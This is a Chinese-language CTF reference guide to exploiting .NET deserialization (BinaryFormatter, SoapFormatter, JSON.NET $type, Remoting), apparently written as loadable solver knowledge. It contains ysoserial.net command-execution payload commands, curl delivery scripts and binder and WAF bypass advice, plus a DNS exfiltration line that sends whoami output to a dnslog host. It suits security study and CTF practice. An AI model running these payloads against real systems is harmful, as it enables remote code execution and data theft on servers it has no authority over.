---
title: "CTF Web - .NET 反序列化 gadget 与利用"
categories: ["web"]
topics:
  - "BinaryFormatter/SoapFormatter/NetDataContractSerializer 的线格式"
  - "ObjectDataProvider 与 TypeConfuseDelegate gadget 构造"
  - "JSON.NET TypeNameHandling 与 __type 注入面"
  - ".NET Remoting 与 TypeFilterLevel 边界"
  - "版本演进与 BinaryFormatter 禁用机制"
  - "无回显场景的验证与外带"
signals:
  - "base64 载荷以 AAEAAA 开头且紧跟连续斜杠"
  - "请求体含 $type 或 __type 键"
  - "SOAP-ENV:Envelope 出现在 POST body"
  - "报错含 Binary stream does not contain a valid BinaryHeader"
  - "报错含 Could not load file or assembly 或 Unable to find assembly"
  - "端口 8080/8081 出现非 HTTP 的二进制长连接"
  - "响应头 X-AspNet-Version: 4.0.30319 且路径为 .asmx/.svc"
  - "config 中出现 binaryServerFormatterSinkProvider 或 TypeFilterLevel"
load_when: "目标出现上述信号、需要判断 .NET 反序列化入口与 gadget 兼容性时加载本文"
---

# CTF Web - .NET 反序列化 gadget 与利用

> **适用版本**：.NET Framework 2.0–4.8（`SYSLIB0011` 警告自 .NET 5 起）；.NET 5–9 逐步禁用/移除 BinaryFormatter；JSON.NET 6.0–13.x
> **最后更新**：2026-12-13
> **覆盖**：四种 formatter 的魔数与识别、gadget 构造原理、Web 侧触发点枚举、JSON.NET/Remoting 路线、版本禁用机制与绕过取舍
> **参考**：Microsoft Learn（BinaryFormatter 安全指南、SerializationBinder）、ysoserial.net、ExploitRemotingService、Newtonsoft.Json 文档

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

.NET 反序列化的核心不是「找到某个类」，而是「找到哪个 formatter 在读用户输入」。不同 formatter 能承载的 gadget 集合完全不同，先定 formatter 再挑 gadget，顺序反了会白做几小时。

**判据（看到 X 说明 Y）**

1. base64 解码后前 17 字节是 `00 01 00 00 00 ff ff ff ff 01 00 00 00 00 00 00 00` → BinaryFormatter 流头（`SerializationHeaderRecord`，RootId=1、HeaderId=-1），该 entry 一定吃 gadget。
2. 文本形式 base64 以 `AAEAAA` 开头并紧跟一串 `/` → 同一件事的肉眼版判据，直接拿去 `base64 -d | xxd` 就能确认。
3. JSON 里出现 `$type` 字段 → Newtonsoft.Json 的 `TypeNameHandling` 被设为 `Auto`/`All`/`Objects`，是反序列化点里最容易打的一类。
4. JSON 里出现 `__type`（双下划线）→ ASP.NET AJAX 的 `JavaScriptSerializer` 或 WCF 的 `DataContractJsonSerializer`，语义与 `$type` 不同但同样可指定类型。
5. POST body 以 `<SOAP-ENV:Envelope` 或 `<soap:Envelope` 开头 → `SoapFormatter` 或 WCF basicHttpBinding，前者在 `.asmx` 老服务上常见。
6. 报错含 `Binary stream 'X' does not contain a valid BinaryHeader` → 服务端确实在用 BinaryFormatter 解析，且解析到了你送进去的字节流，是「入口确认」的铁证。
7. 报错含 `Could not load file or assembly 'Foo, Version=...'` → gadget 类型解析成功但目标机没有对应程序集，说明类型名与强名要按目标环境改写。
8. 报错含 `Unable to find assembly 'Foo'` 或 `SerializationException: Type is not resolved` → `SerializationBinder` 或 `TypeFilterLevel` 在拦，先确认是否白名单。
9. 端口 8080/8081/9000 上出现带 `tcp://host:port/ObjectUri` 的流量或握手后长连接 → .NET Remoting 的 TcpChannel，默认走 BinaryFormatter。
10. 路径 `*.asmx`、`*.svc`、`*.rem`、`*.soap` 且响应带 `X-AspNet-Version` → 老式 WebService/WCF/Remoting 端点，逐一看 `web.config` 里的 `TypeFilterLevel`。
11. 上传功能接受 `.resx`、`.resources`、`.xaml`、`.config` → 可能触发 `ResourceReader`/`XamlReader` 的二次反序列化，属于少见但高价值的入口。
12. 页面加载 `PresentationFramework` 相关脚本或 WPF 组件 → `XamlReader.Parse` 路线可用，`ObjectDataProvider` gadget 的成功率显著上升。

**决策（看到 X → 下一步做什么）**

- 确认 BinaryFormatter 且无 binder → 直接上 `TypeConfuseDelegate`，它不依赖额外程序集，先验证执行再谈文件落地。
- 报「找不到程序集」→ 不要换 gadget，先用报错里的程序集名去 `bin/` 或 GAC 里找，把强名补对即可。
- 是 JSON 且带 `$type` → 用 `-f Json.Net` 生成，注意 payload 要能被目标模型的属性接受（有时要包一层 `ExpandedWrapper`）。
- 是 `.asmx` 且 body 是 SOAP → 用 `-f SoapFormatter`，并把 `TypeFilterLevel` 与 `web.config` 对齐。
- 是 Remoting 且 `TypeFilterLevel=Low` → 只能打 `ISerializable` 白名单内类型，先枚举服务端可序列化对象，再决定是否值得继续。
- 只有延时信号、没有回显 → 立刻转 `ping`/DNS 外带，拿到「执行成功」的证据再优化 payload。
- 目标跑在 .NET 5+ 且 BinaryFormatter 被禁 → 转 JSON.NET / `System.Text.Json` 多态 / `XamlReader`，别再试 BinaryFormatter。
- 发现 `SerializationBinder` 白名单 → 读源码或反编译 `bin/*.dll` 找白名单里的类型，从白名单内部找 gadget 组合。

**补测清单（按序执行，命中即止）**

1. 对每个可疑参数做 `base64 -d`，看前 17 字节是否是 BinaryFormatter 头。
2. 在 JSON 请求里插一个 `"$type":"System.Object, mscorlib"` 看返回是否变成 500 或类型错误（探测 `TypeNameHandling`）。
3. 对 `.asmx` 发一个最小 SOAP 请求，确认 `soap:Envelope` 被接受而不是 400。
4. `nmap -sV -p 8080,8081,9000` 看是否识别为 `.NET Remoting` 或裸 TCP。
5. 请求 `/web.config`、`/bin/`、`/App_Code/`，找 `TypeFilterLevel` 与自定义 `SerializationBinder`。
6. 用 `ysoserial.exe -l` 对照目标程序集清单，圈出可用 gadget。
7. 用 `ping -n 3 127.0.0.1` 版本 payload 做一次延时基线，记录正常与异常的耗时差。

## 核心知识点

### 四种 formatter 的线格式与危险面

- `BinaryFormatter`：二进制、带类型信息、默认就能反序列化任意 `[Serializable]` 类型，是危险面最大的一种。
- `SoapFormatter`：XML 的 SOAP 编码，仍携带完整类型名（`a1:TypeName`），常见于 .NET 1.x/2.0 的 `.asmx` 与 Remoting over HTTP。
- `NetDataContractSerializer`：WCF 的「带类型」序列化器，XML 里每个元素带 `z:Type`/`i:type`，只要 binder 不拦就能指定任意类型。
- `DataContractSerializer`：默认不带类型信息，只有显式配置 `DataContractResolver` 或已知类型集合时才可能被利用，优先级最低。
- `LosFormatter`：ASP.NET 的 ViewState 序列化器，内部还是 BinaryFormatter，受 machineKey 保护，单独一篇讲。
- `ObjectStateFormatter`：与 LosFormatter 同源，ViewState 之外还用于 `__EVENTVALIDATION`。
- 判定顺序：先看是不是 XML（是 → Soap/NetDataContract），再看有没有类型名（有 → 可打），最后才看二进制魔数。
- 同一份 payload 换 formatter 会整体失效：`-f BinaryFormatter` 的产物塞进 SOAP 端点只会得到 400。

| formatter | 魔数/开头 | 典型入口 | 可利用性 |
| --- | --- | --- | --- |
| BinaryFormatter | `00 01 00 00 00 ff ff ff ff` | 自定义协议、上传、Remoting | 高（无 binder 时） |
| SoapFormatter | `<SOAP-ENV:Envelope` | `.asmx`、Remoting HTTP | 中高 |
| NetDataContractSerializer | `<a:anyType i:type="...">` | WCF net.tcp/basicHttp | 中（看 binder） |
| DataContractSerializer | 纯 XML 无类型 | WCF 默认 | 低 |
| LosFormatter | `ff 01 32`（未被 MAC 包裹时） | `__VIEWSTATE` | 取决于 machineKey |

```python
import base64, binascii, sys
data = base64.b64decode(sys.argv[1] + "=" * (-len(sys.argv[1]) % 4))
BF = bytes.fromhex("0001000000ffffffff0100000000000000")
print("len:", len(data), "head:", binascii.hexlify(data[:17]).decode())
print("binaryformatter:", data.startswith(BF))
print("losformatter:", data[:2] == b"\xff\x01", "token:", hex(data[2]) if len(data) > 2 else "-")
```

### gadget 的两条主脉：ObjectDataProvider 与 TypeConfuseDelegate

- `TypeConfuseDelegate` 的机制是「反序列化时把委托还原成方法指针」：`SortedSet<string>` 的 `IComparer` 被替换为 `Comparison<string>` 委托，委托目标指向 `Process.Start(string, string)`。
- 它能成立的关键是 `DelegateSerializationHolder` 会信任流里携带的 `MethodInfo`（类型名 + 方法名 + 签名），反序列化即绑定，不需要事先存在该委托实例。
- `TypeConfuseDelegate` 不依赖 `System.Windows.*`，所以在 Server Core / 精简镜像上也常能成功，是 BinaryFormatter 场景的第一选择。
- `ObjectDataProvider` 的机制是 XAML/序列化还原时调用 `ObjectType` 的无参构造并反射执行 `MethodName`，把 `MethodParameters` 作为实参。
- 它的天然形态是 XAML：`XamlReader.Parse` 或 `Load` 遇到 `<ObjectDataProvider>` 就会实例化 `Process` 并调用 `Start("cmd", "/c ...")`。
- 序列化形态下需要 `ExpandedWrapper<T>` 包一层才能让 `MethodParameters` 在反序列化期间被填充，这是它比 TypeConfuseDelegate 麻烦的地方。
- `ActivitySurrogateSelector` 走的是 `System.Workflow.ComponentModel.Activity` 的 `ISerializable` 与类型校验绕过，适合 .NET 4.x 且装了 WF 程序集的机器。
- 选择顺序：`TypeConfuseDelegate` → `ObjectDataProvider` → `ActivitySurrogate*` → `TextFormattingRunProperties`，前两个覆盖大多数 CTF 目标。

```csharp
// 漏洞代码的样子：没有 binder、没有白名单、直接 Deserialize
var formatter = new BinaryFormatter();
var obj = formatter.Deserialize(request.InputStream);   // 任意类型都会被实例化
// 修复方向：SerializationBinder 白名单 + 关闭 TypeNameHandling + 禁用 BinaryFormatter
```

### Web 侧的七类触发点

- 自定义二进制协议：上传/导入功能读 `BinaryFormatter`，常见于 `.dat`、`.bin`、`.cache` 备份导入。
- `ViewState`/`__EVENTVALIDATION`：受 machineKey 保护，属于「有 key 才有戏」的一条独立路线。
- `JSON.NET`：`TypeNameHandling.Auto` + 模型属性为 `object` 时最危险，`$type` 直接控制实例化类型。
- ASP.NET AJAX `JavaScriptSerializer`：`__type` 字段，老 `.asmx` 与 `ScriptService` 常见。
- WCF `net.tcp`/`net.pipe`：`NetDataContractSerializer`，需要 `TypeFilterLevel` 与 binder 配合。
- .NET Remoting `tcp://`：默认 BinaryFormatter，`TypeFilterLevel` 默认 `Low`（只允许基础类型），改成 `Full` 就是灾难。
- 文件解析器：`.resx`（`ResourceReader` 反序列化）、`.xaml`（`XamlReader`）、`BinaryFormatter` 的 `.resources`。

- 触发点优先级：HTTP 参数绑定 > 上传文件解析 > 缓存/会话读取；前两类有 WAF 覆盖，后两类常被漏掉。

### JSON.NET 的 `$type` 与 binder 行为

- `TypeNameHandling.None`（默认）不读 `$type`；`Auto`/`All`/`Objects`/`Arrays` 才会，`Auto` 只在声明类型为 `object`/接口时生效。
- `$type` 的值是程序集限定名，例如 `"System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"`。
- `SerializationBinder` 会拦截类型解析：默认 `DefaultSerializationBinder` 不限制，只有自定义 binder 才有白名单能力。
- 常见 gadget 是 `ObjectDataProvider`（需要无参构造 + 可写属性 + 反射调用）或 `ExpandedWrapper<ObjectDataProvider, ...>`。
- JSON.NET 的 gadget 往往要「属性可写 + 构造函数无参」两个条件同时满足，所以目标模型若全是 `record`/只读属性，成功率会掉。
- 报错 `Could not create an instance of type ...` 说明类型被找到了但构造失败，换 gadget 而不是怀疑入口。

- `TypeNameHandling.All` 与 `Auto` 的区别在于是否给数组/对象都加 `$type`，后者更隐蔽；判断时看响应里是否回显 `$type` 字段。
- `SerializationBinder` 若只做前缀白名单（`StartsWith("MyApp.")`），可用同前缀的恶意类型或程序集限定名绕过，先枚举 binder 规则。

### .NET Remoting 与 TypeFilterLevel

- Remoting 的 `TcpChannel` 默认端口 8080，握手后就是 BinaryFormatter 流，用 `tcp://host:8080/RemoteObject` 描述。
- `BinaryServerFormatterSinkProvider.TypeFilterLevel` 默认 `Low`：只允许 `ISerializable` 白名单中的类型（如 `Hashtable`、`Exception`），gadget 常被拒。
- 服务端设为 `Full` 时任意 `[Serializable]` 类型都能还原，等于把 BinaryFormatter 直接暴露在网络上。
- `HttpChannel` 走 SOAP，同样受 `TypeFilterLevel` 约束，但可以用 `SoapFormatter` 的 XML 形态绕过 WAF 的二进制检测。
- 服务端 URI 常是 `RemoteObject`、`HelloService`、`Service` 之类的字符串，先枚举再决定要不要打。
- 枚举方式：连上去发一个最小帧，看返回的 `MethodReturn` 报错里是否带类型名与 URI 提示。

- `TypeFilterLevel.Low` 只放行基础类型，`Full` 才允许 `ObjectDataProvider`；用报错里的 binder 拒绝信息判断目标是哪一档。
- Remoting 的 `tcp://` 端口若可达，`TypeFilterLevel` 与 binder 常是默认值，优先级高于 HTTP 入口。

### 版本演进与禁用机制

- .NET 5 起 `BinaryFormatter` 标注 `[Obsolete]` 并给出 `SYSLIB0011` 诊断，编译期就提示不要用。
- 项目级开关 `<EnableUnsafeBinaryFormatterSerialization>true</EnableUnsafeBinaryFormatterSerialization>` 才能在 .NET 5/6/7 上继续用。
- .NET 8 把「允许」进一步收紧，.NET 9 起 `BinaryFormatter` 直接抛异常/移除，目标是老框架的题才值得押注。
- `System.Text.Json` 默认不做多态反序列化，只有显式 `JsonPolymorphic`/`JsonDerivedType` 或自定义 `JsonConverter` 才可能被利用。
- `Newtonsoft.Json` 13.x 仍支持 `TypeNameHandling`，插件/老代码引入后风险与框架版本无关。
- WCF 在 .NET Core 上被 `CoreWCF` 替代，`NetDataContractSerializer` 的可用性因此变差，打之前先确认运行时。
- 判断目标运行时：`X-AspNet-Version: 4.0.30319` 只能说明是 Framework；Core 站点通常没有这个头，且 `Server: Kestrel`。

- .NET 5+ 默认关闭 `BinaryFormatter`（需 `EnableUnsafeBinaryFormatterSerialization` 开关），payload 过了 binder 也可能在入口直接抛 `PlatformNotSupportedException`。

### 通道适配：同一条 payload 的四种投递形态

- 入口的 `Content-Type` 基本决定了服务端用哪个 formatter：form 走 `LosFormatter`/`BinaryFormatter` 字段，JSON 走 `Json.NET`，XML 走 `XmlSerializer`/`DataContractSerializer`，裸字节走 `BinaryFormatter`。
- 裸二进制不被 WAF 的 base64 规则命中，但过不了只收文本的入口；先用最小探测确认入口收文本还是收字节。
- JSON 通道最常被 `TypeNameHandling.None` 关掉：可试探 `$type` 大小写、`__type`（前端侧写法）、`$values` 包一层数组、`$id`/`$ref` 引用链。
- SOAP 通道里 `base64Binary` 元素是 `BinaryFormatter` 的经典载体；`<ArrayOfAnyType>` 内塞 `ObjectDataProvider` 同样能触发。
- `Content-Type` 与 body 不符时，`FormValueProvider` 会按 form 解析，payload 被当普通字符串丢弃，表现为「200 但什么都没发生」。
- chunked 分块能绕过按 `Content-Length` 做的长度检查，前提是服务端自己正确处理分块，别把 `413` 当成捕获失败。
- 多层网关各解码一次：base64 → urlencode → base64 的顺序必须与目标解码顺序一致，否则头字节与 MAC 全错。
- `Content-Encoding: gzip` 压缩 body 可以过体积限制，但服务端不支持时直接 415，先用一个正常 gzip 请求验证支持性。
- 上传点（头像、导入、许可证、报表模板）往往原样落盘后异步解析，比 HTTP body 更宽容，优先级高于正门。
- 文件型通道同样算入口：session 状态文件、落盘的 ViewState、license、缓存对象，读盘即反序列化，完全绕开 HTTP 限额。
- 同一条 gadget 只需换封装，不必重写：`ysoserial.exe -f <formatter> -g <gadget> -o base64` 的输出即可喂给不同入口。

| 入口 MIME | 期望 formatter | 落地要点 |
| --- | --- | --- |
| `application/x-www-form-urlencoded` | LosFormatter / BinaryFormatter | 字段名要对，注意 `+` 被解成空格 |
| `application/json` | Json.NET | `$type` 是否被 binder 放行 |
| `text/xml`、`application/soap+xml` | XmlSerializer / DataContractSerializer | 命名空间与元素顺序严格 |
| `application/octet-stream` | BinaryFormatter | 裸字节，需 `--data-binary` |
| multipart 上传 | 视落盘后解析方式 | 先落盘再触发，注意扩展名过滤 |

```bash
# 同一条 gadget 换四种封装投递（payload.bin 为裸 BinaryFormatter 字节）
PAY=$(base64 -w0 payload.bin)
curl -s -X POST http://t/api/upload -H 'Content-Type: application/octet-stream' --data-binary @payload.bin
curl -s -X POST http://t/api/form   --data-urlencode "data=$PAY"
curl -s -X POST http://t/api/json   -H 'Content-Type: application/json' \
     --data "{\"payload\":\"$PAY\",\"\$type\":\"System.Data.DataSet, System.Data\"}"
curl -s -X POST http://t/api/soap   -H 'Content-Type: text/xml' --data @payload.xml
```

## 攻击链与解题流程

### Step 1 定位反序列化入口

**目的**：从所有用户可控输入里挑出「真的会被反序列化」的那一个，避免在纯 JSON 解析上浪费时间。
**命令**：`curl -s -X POST http://t/api/import -H 'Content-Type: application/octet-stream' --data-binary @probe.bin -o resp.txt -w "%{http_code}\n"; grep -iE 'binaryheader|serializ|assembly' resp.txt`
**失败分支**：没有任何报错差异时，改发一个半截的 base64 并观察 500 的栈，栈里出现 formatter 类名才算命中；仍无反应就换下一个参数。

### Step 2 确定 formatter 与目标程序集

**目的**：把 payload 的格式与目标运行时对齐，并确认 gadget 依赖的程序集在不在。
**命令**：`curl -s http://t/bin/ | grep -oE '[A-Za-z0-9._]+\.dll'`；同时核对 `web.config` 里的 `TypeFilterLevel` 与 `assembly` 绑定。
**失败分支**：`bin/` 不可列时用报错反推——故意送一个不存在的类型名，看错误里的程序集加载路径，再决定换 gadget 还是补强名。

### Step 3 生成 payload（先验证执行，再谈落地）

**目的**：用最小副作用证明反序列化真的执行了代码。
**命令**：`ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "cmd /c ping -n 5 127.0.0.1" -o base64`
**失败分支**：目标报「找不到程序集」→ 换 `-g ObjectDataProvider` 或补全强名；报「类型被拒」→ 是 `TypeFilterLevel` 或 binder 在拦，转 Step 4 的绕过。

### Step 4 绕过 binder / TypeFilterLevel

**目的**：在类型白名单或过滤器存在时仍然让 gadget 落地。
**命令**：`ysoserial.exe -g ActivitySurrogateDisableTypeCheck -f BinaryFormatter -c "cmd /c whoami" -o base64`（配合目标 4.8 的校验逻辑）
**失败分支**：白名单只放行 `Hashtable`/`Exception` 时，转「白名单内类型 + 二次反序列化」组合；都不行则退回 JSON.NET 路线，别死磕 BinaryFormatter。

### Step 5 取回结果并固化利用

**目的**：从「能执行」推进到「能稳定拿 flag/落地文件」。
**命令**：`ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "cmd /c copy C:\\flag.txt C:\\inetpub\\wwwroot\\f.txt" -o base64`，随后 `curl http://t/f.txt`。
**失败分支**：目标不能出网也不能写 web 目录时，改用 DNS 外带（`nslookup $(whoami).x.dnslog`）或写临时目录后用 LFI 读，两条路都失败才考虑反弹 shell。

## 常见变体与绕过

- **TypeConfuseDelegate**：委托 + `SortedSet` 触发 `Process.Start`；判据是 payload 在无额外程序集的机器上也能过，报错里不出现 `Could not load assembly`。
- **ObjectDataProvider（序列化形态）**：需要 `ExpandedWrapper` 包装；判据是目标报 `MissingMethodException` 而不是类型解析失败。
- **ObjectDataProvider（XAML 形态）**：`XamlReader.Parse` 直接执行；判据是上传 `.xaml` 后返回 200 且页面出现新进程痕迹。
- **ActivitySurrogateSelector**：绕过 `Activity` 类型校验；判据是 4.x 目标上普通 gadget 被拒而它能过。
- **TextFormattingRunProperties**：依赖 VS/PowerShell 程序集；判据是目标 `bin/` 或 GAC 里有 `Microsoft.VisualStudio.Text.*`。
- **JSON.NET `$type`**：`TypeNameHandling.Auto` 下生效；判据是插入 `$type` 后错误从「字段缺失」变成「类型无法创建」。
- **ASP.NET AJAX `__type`**：`JavaScriptSerializer` 路线；判据是 `.asmx` 端点接受 `{"__type":"...","x":1}`。
- **Remoting `TypeFilterLevel=Full`**：网络侧直接 BinaryFormatter；判据是 `tcp://` 端口上送 payload 后返回 `MethodReturn` 而不是断连。
- **WCF `NetDataContractSerializer`**：XML 里带 `i:type`；判据是 SOAP 响应回显 `SerializationException` 且提到具体类型名。
- **双阶段（先写文件再触发）**：先落一个 `.dll`/`.xaml` 再用第二个入口加载；判据是两次请求的报错分别对应「写」与「读」。

- **Content-Type 与载体错配**：form 入口收到 JSON 文本；判据是 `$type` 被当普通字段接收且全程无 415。
- **本体被二次 base64**：网关先解一层再交给应用；判据是单层解码报头字节错误、双层解码后完全合法。
- **chunked 绕长度检查**：服务端按 `Content-Length` 限长、实际按 chunk 读取；判据是超限 payload 分块后返回 200。

- **SOAP 通道 `base64Binary` 落地失败**：命名空间或元素顺序不符；判据是服务端回 SOAP Fault 而不是 415。
- **上传点扩展名过滤不足**：落盘后才异步解析；判据是 `.json`/`.txt` 被拒而 `.bin` 通过并触发解析。

## 工具与脚本模板

- **ysoserial.net**：`-g` 选 gadget、`-f` 选 formatter、`-c` 给命令、`-o base64|raw|hex` 选输出；`-l` 列出全部组合。
- **ExploitRemotingService**：打 .NET Remoting，`-s tcp://host:8080/Uri -c "cmd /c ..."`，先跑探测模式确认 `TypeFilterLevel`。
- **dnSpy**：调试/反编译目标 `bin/*.dll`，看 `Serializable` 类型、binder 实现与 `TypeFilterLevel` 配置。
- **ILSpy**：命令行反编译 `ilspycmd -p -o out target.dll`，适合批量导出程序集。
- **ysoserial.net 的 `--test` 模式**：本地起监听验证 payload 结构，确认是序列化问题而不是网络问题。
- **Burp Suite**：改 `Content-Type` 与二进制 body，观察 500 栈，比 curl 更容易做对比实验。
- **xxd / hexdump**：确认 payload 头部魔数，排除 base64 被中间层改写。
- **`base64 -d`**：把服务端返回的 payload 反解，核对是否与本地生成的一致。
- **httpx**：`httpx -td -mc 200` 快速筛出 `.asmx`/`.svc` 端点。
- **nmap**：`nmap -sV -p 8080,8081,9000 --script=banner` 识别 Remoting/WCF 端口。
- **ysoserial.net + `--minify`**：生成体积更小的 payload，绕开某些长度限制。
- **`Procdump`/`w3wp` 附加**（仅本地复现）：观察反序列化时的调用栈，确认 gadget 命中点。

```python
# 依赖：requests；用途：对疑似 JSON.NET 的入口做 $type 探测
import requests, json, sys
url = sys.argv[1]
body = {"id": 1, "$type": "System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"}
r = requests.post(url, json=body, timeout=5)
print(r.status_code, r.text[:400])
# 若返回 500 且提到 "Could not create an instance" / "Unable to resolve type"，
# 说明 TypeNameHandling 已开启，可继续构造 gadget。
```

- **base64/gzip**：`base64 -w0` 生成无换行串，`gzip -9` 压 body 验证 `Content-Encoding` 支持性。
- **curl `--data-binary`**：裸字节必须走 `--data-binary`，`--data` 会按文本处理并吃掉换行。

- **ysoserial.net `-o` 输出格式**：`-o base64|hex|raw` 直接产出可贴的字段值，省一次手工编码。

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| payload 一发就 400/500 且无栈 | 入口不是这个 formatter | 回 Step 1，用半截 payload 触发真实栈 |
| 报 `Could not load file or assembly` | gadget 依赖的程序集不在目标机 | 换不依赖额外程序集的 gadget，或从 `bin/` 找真实版本 |
| 报 `Type is not resolved` | 有 `SerializationBinder` 或白名单 | 反编译看白名单，从白名单内类型组合 gadget |
| 本地成功、目标无反应 | 运行时版本不同（4.0 vs 4.8） | 在目标同版本环境生成 payload |
| JSON 里 `$type` 被忽略 | `TypeNameHandling` 是默认 `None` | 换参数或换入口，别改 payload 结构 |
| Remoting 端口连通但无回包 | `TypeFilterLevel=Low` | 改打 `ISerializable` 白名单类型或放弃该端口 |
| 命令执行成功但读不到文件 | 工作目录或权限不对 | 写 `%TEMP%` 或 `C:\inetpub\wwwroot`，或直接外带 |
| 报关 `ping` 无延时差异 | payload 未执行或进程被拦 | 用 DNS 外带交叉验证，排除计时误差 |

- 验证：payload 让响应时间稳定增加约 5s（`ping -n 5 127.0.0.1`），才算执行成功。
- 验证：故意把 `$type` 改成不存在的类型，返回错误随之变化，才算 `TypeNameHandling` 真的开启。
- 验证：同一 payload 在本地同版本运行时能弹出计算器，说明构造本身没问题，剩下的是环境差异。
- 验证：`bin/` 里的 DLL 版本与报错里的程序集版本一致，才能断定「找不到程序集」是版本问题而非路径问题。
- 验证：Remoting 探测帧收到 `MethodReturn` 而不是 TCP RST，才算 URI 与协议都对。
- 验证：写文件的 payload 必须能从 HTTP 侧取回同样字节，才算落地成功（避免只写了临时目录）。

## 进阶方向

- 研究 `SerializationBinder` 白名单内的「二次反序列化」组合：白名单类型里哪些属性能塞入另一段序列化流。
- 对 `ActivitySurrogateSelector` 在 .NET 4.8 不同补丁级别下做成功率矩阵，记录 `System.Workflow` 的补丁差异。
- 复现 `net.tcp` 上 `NetDataContractSerializer` 的 `i:type` 注入，重点是 `TypeFilterLevel` 与 `binder` 的组合。
- 研究 `System.Text.Json` 自定义 `JsonConverter` 被滥用时的多态反序列化面，构造一个 `JsonDerivedType` 之外的绕过。
- 把 `XamlReader` 的 gadget 做成最小可读样本，验证 `XamlReader.Parse` 与 `Load` 两种入口的差异。
- 分析 `BinaryFormatter` 的 `ObjectManager` 修正（fixups）机制，理解为什么某些 payload 在跨版本时会静默失败。
- 在 WAF 侧测量 base64 前缀、长度与熵对 `.NET 反序列化` 规则的命中情况，找出可用编码变形。

- 在文件型通道（上传后异步解析）上测量落盘与触发的延迟，评估异步反序列化的可利用窗口。

## 参考来源

- Microsoft Learn, BinaryFormatter 安全指南：https://learn.microsoft.com/en-us/dotnet/standard/serialization/binaryformatter-security-guide （访问于 2026-12-13）
- Microsoft Learn, BinaryFormatter 类：https://learn.microsoft.com/en-us/dotnet/api/system.runtime.serialization.formatters.binary.binaryformatter （访问于 2026-12-13）
- Microsoft Learn, SerializationBinder 类：https://learn.microsoft.com/en-us/dotnet/api/system.runtime.serialization.serializationbinder （访问于 2026-12-13）
- GitHub, pwntester/ysoserial.net：https://github.com/pwntester/ysoserial.net （访问于 2026-12-13）
- GitHub, tyranid/ExploitRemotingService：https://github.com/tyranid/ExploitRemotingService （访问于 2026-12-13）
- GitHub, icsharpcode/ILSpy：https://github.com/icsharpcode/ILSpy （访问于 2026-12-13）
- Newtonsoft.Json 文档, TypeNameHandling 枚举：https://www.newtonsoft.com/json/help/html/T_Newtonsoft_Json_TypeNameHandling.htm （访问于 2026-12-13）
- OWASP, Deserialization of untrusted data：https://owasp.org/www-community/vulnerabilities/Deserialization_of_untrusted_data （访问于 2026-12-13）
- PortSwigger, Insecure deserialization：https://portswigger.net/web-security/deserialization （访问于 2026-12-13）
